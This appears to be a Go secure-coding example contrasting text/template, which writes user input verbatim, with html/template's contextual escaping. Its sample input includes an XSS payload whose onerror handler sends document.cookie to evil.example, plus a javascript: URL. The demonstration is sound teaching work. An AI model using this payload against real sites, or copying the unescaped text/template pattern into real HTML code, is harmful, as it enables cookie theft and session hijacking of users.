// XSS: text/template (or string building) writes user input verbatim;
// html/template escapes it for the context it appears in: HTML text,
// attributes, URLs and JavaScript each get different escaping.
package main

import (
	htmltemplate "html/template"
	"os"
	texttemplate "text/template"
)

const page = `<p>Review by {{.Name}}</p>
<a href="{{.Website}}">website</a>
<script>var author = "{{.Name}}";</script>
`

type Review struct{ Name, Website string }

func main() {
	evil := Review{
		Name:    `<img src=x onerror="fetch('//evil.example/steal?c='+document.cookie)">`,
		Website: `javascript:alert(1)`,
	}

	os.Stdout.WriteString("--- text/template // VULNERABLE: renders attacker HTML and script\n")
	// VULNERABLE: text/template does no escaping; never use it for HTML.
	t := texttemplate.Must(texttemplate.New("p").Parse(page))
	t.Execute(os.Stdout, evil)

	os.Stdout.WriteString("--- html/template (contextual auto-escaping)\n")
	h := htmltemplate.Must(htmltemplate.New("p").Parse(page))
	h.Execute(os.Stdout, evil)
}
